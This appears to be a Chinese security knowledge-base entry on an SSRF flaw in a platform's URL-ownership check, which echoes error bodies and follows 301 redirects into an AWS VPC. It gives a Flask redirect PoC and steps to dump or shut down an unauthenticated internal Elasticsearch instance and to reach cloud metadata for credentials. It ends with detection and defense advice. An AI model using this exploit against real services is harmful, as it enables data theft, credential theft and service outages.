---
id: web-generic-ssrf-url-verify-apptxt-echo-redirect-aws-vpc-elasticsearch
title: URL 所有权校验（verify-url 抓 app.txt）回显非 200 响应正文且跟随 301：重定向进 AWS VPC 访问未授权 Elasticsearch 9200
type: scenario
domain: web
path: web/generic/ssrf
technique: url-verify-apptxt-echo-301-redirect-aws-vpc-elasticsearch
tags:
- web
- ssrf
- redirect
- cloud
- aws
- elasticsearch
- echo
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1371
  verified_at: '2026-12-18T17:39:39+08:00'
  notes: 已对照原文核对 verify-url 抓 app.txt、非 200 回显完整响应正文、跟随 301 重定向进 AWS VPC Elasticsearch 9200、/_shutdown、150+ 内部主机一致；已泛化目标域名。
url: /docs/web/generic/ssrf/web-generic-ssrf-url-verify-apptxt-echo-redirect-aws-vpc-elasticsearch/
draft: false
kb_aliases:
- verify-url app.txt SSRF
- URL 校验回显响应正文 SSRF
- 301 重定向进 VPC Elasticsearch
- app.txt 重定向 SSRF
- 云 VPC 内网 ES 未授权
---

## 一句话结论

应用托管平台创建应用时的 URL 所有权校验（verify-url）会去抓 `<project URL>/app.txt`，若响应码不是 200 就把该响应的**完整 HTTP 正文回显**给用户，并且**跟随 301 重定向**；攻击者把自己域名的 app.txt 路由返回 301 指向任意地址即可得到有回显的 SSRF。由于校验服务位于 AWS VPC 内，重定向到 VPC 内的 Elasticsearch :9200（默认无鉴权）能经 REST API 导出数据甚至 `_shutdown` 关机——原文称超过 150 台内部主机（internal-* ELB 等）可经此 SSRF 访问。

## 原理

- **verify-url 的校验逻辑**：用户在 create-app 表单填「project URL」（如 https://attacker.example/），再请求 verify-url；服务端 HTTP 客户端抓取 `<project URL>` 根目录的 `app.txt` 验证归属，若该响应码 != 200，就把这次抓取的完整 HTTP 响应正文返回给请求者。
- **跟随重定向造成越界**：攻击者的 `/app.txt` 路由返回 301 指向任意 URL（原文 Flask `redirect("http://internal-xxx:9200/...", 301)`）。服务端 HTTP 客户端自动跟随 301 对新目标重新发请求——初始 URL 的「属于我自己域名」校验不覆盖重定向后的目标，且回显逻辑把重定向目标的响应原样带回 → 全回显 SSRF。
- **内网主机名来源**：对目标域做 DNS 爆破并用 AltDNS 的模式变异生成候选，解析出 `internal-*.us-west-2.elb.amazonaws.com` 等内部主机名（原文：对目标域实施 DNS 爆破后，通过 altDNS 获得的样本数据即为此类 internal-* ELB 域名）。
- **内网 Elasticsearch 9200**：向 `http://<internal-es>:9200/_search?pretty=true&source=...` 发无效查询，返回 400 Bad Request + `SearchPhaseExecutionException` / `JsonParseException` 报错——既证明可达，又泄露 ES 版本/分片错误；ES 默认配置无身份认证，可用 REST API 枚举索引、导出数据，`http://<es>:9200/_shutdown` 还能直接关闭实例。
- **为什么成立**：SSRF 三要素叠加——攻击者可控的重定向目标 + 非 200 响应正文回显 + 出口主机在云 VPC 内（能访问 VPC 内其他主机）。普通 URL 白名单校验对「重定向目标」不复查，云上同 VPC 的未授权中间件（ES、Redis、元数据等）即成为受害者。

## 触发条件

- 存在服务端抓取用户提供的 URL 并回显其响应内容的功能（URL 归属校验、Webhook 验证、文件拉取等）。
- HTTP 客户端默认跟随 3xx 重定向，且重定向后不重新校验 host / 私网地址。
- 执行抓取的服务器位于云 VPC 内，能访问内部服务（如未授权的 Elasticsearch/CouchDB 等）。
- 攻击者拥有可控的公网域名/服务器并能让其返回 301。

## 利用步骤

1. 在平台 create-app，把 project URL 填成自己的域名（如 https://attacker.example/）。
2. 在自己的服务器上部署一个返回 301 的 `/app.txt`：

   ```python
   from flask import Flask, redirect
   app = Flask(__name__)

   @app.route('/app.txt')
   def custom_redirect():
       return redirect("http://internal-es.us-west-2.elb.amazonaws.com:9200/_search?pretty=true&source=%7b%25%32...", 301)

   if __name__ == '__main__':
       app.run(host='0.0.0.0', port=80)
   ```

3. 请求 verify-url（`https://<verify-host>/verify-url`）：平台抓取 `/app.txt` → 跟随 301 打到内网 ES → 非 200 响应正文被原样回显（确认 SSRF，可读到 ES 报错）。
4. 把重定向目标换成 `...:9200/_cat/indices`、`/_search?pretty=true` 等 ES REST API，枚举索引并导出数据；也可试 `/_shutdown`。
5. 内部主机名：先对平台域做 DNS 爆破/模式变异（如 altDNS 生成 internal-* 候选）再经重定向逐个探测。
6. 其他内网目标：元数据地址（169.254.169.254）拿云凭据、内网管理面板等。

## PoC

```python
# 攻击者服务器 /app.txt：301 跳到内网 Elasticsearch
from flask import Flask, redirect
app = Flask(__name__)

@app.route('/app.txt')
def custom_redirect():
    return redirect("http://internal-xxx.us-west-2.elb.amazonaws.com:9200/_search?pretty=true&source=xxx", 301)
```

```text
# verify-url 回显（节选）：<b>We failed to fetch the text file at your app's URL (...)</b>
# ... <title>... | 404 - Page Cannot Be Found</title> ...      ← 证明响应正文被完整回显
# 指向 ES 后回显：HTTP/1.1 400 Bad Request
#   {"error":"SearchPhaseExecutionException[Failed to execute phase [query], all shards failed]", ...}
```

## 变体与关联

- 同族「302/301 重定向绕过 SSRF 校验」：[[web-generic-ssrf-private-ip-check-302-redirect-localhost-trust]]、[[web-generic-ssrf-allowlist-domain-open-redirect-bypass]]、[[web-generic-ssrf-resumable-range-download-302-follow-stored-file-echo]]。
- 回显/错误信息泄漏：[[web-generic-ssrf-redirect-chain-meta-refresh-error-body]]。
- 变体：307/308 保持方法；重定向到 gopher 打 Redis；跳云元数据拿 IAM 凭据；DNS rebinding 绕过「解析后校验」。
- 边界：部分 HTTP 客户端（如配置了禁止重定向）不跟跳；若重定向后复查 host/私网则失效；需 VPC 内存在可打的内网服务；原文为付费漏洞且未给完整 URL，PoC 为按原文步骤整理。

## 检测与防御

- 检测：代码审计所有「服务端抓取用户 URL」的入口；关注是否跟随重定向、是否把非 2xx 响应正文回显、是否有 DNS 解析后的私网 IP 校验；对出口流量做内网/元数据地址监控。
- 防御：抓取前解析 host 并拒绝私网/回环/元数据地址；禁用或限制重定向（最多 N 跳且每跳重新校验 host/IP）；不向用户回显原始响应体；出口白名单/网络分段，内网 Elasticsearch 等加认证、不放同一 VPC 公网出口。
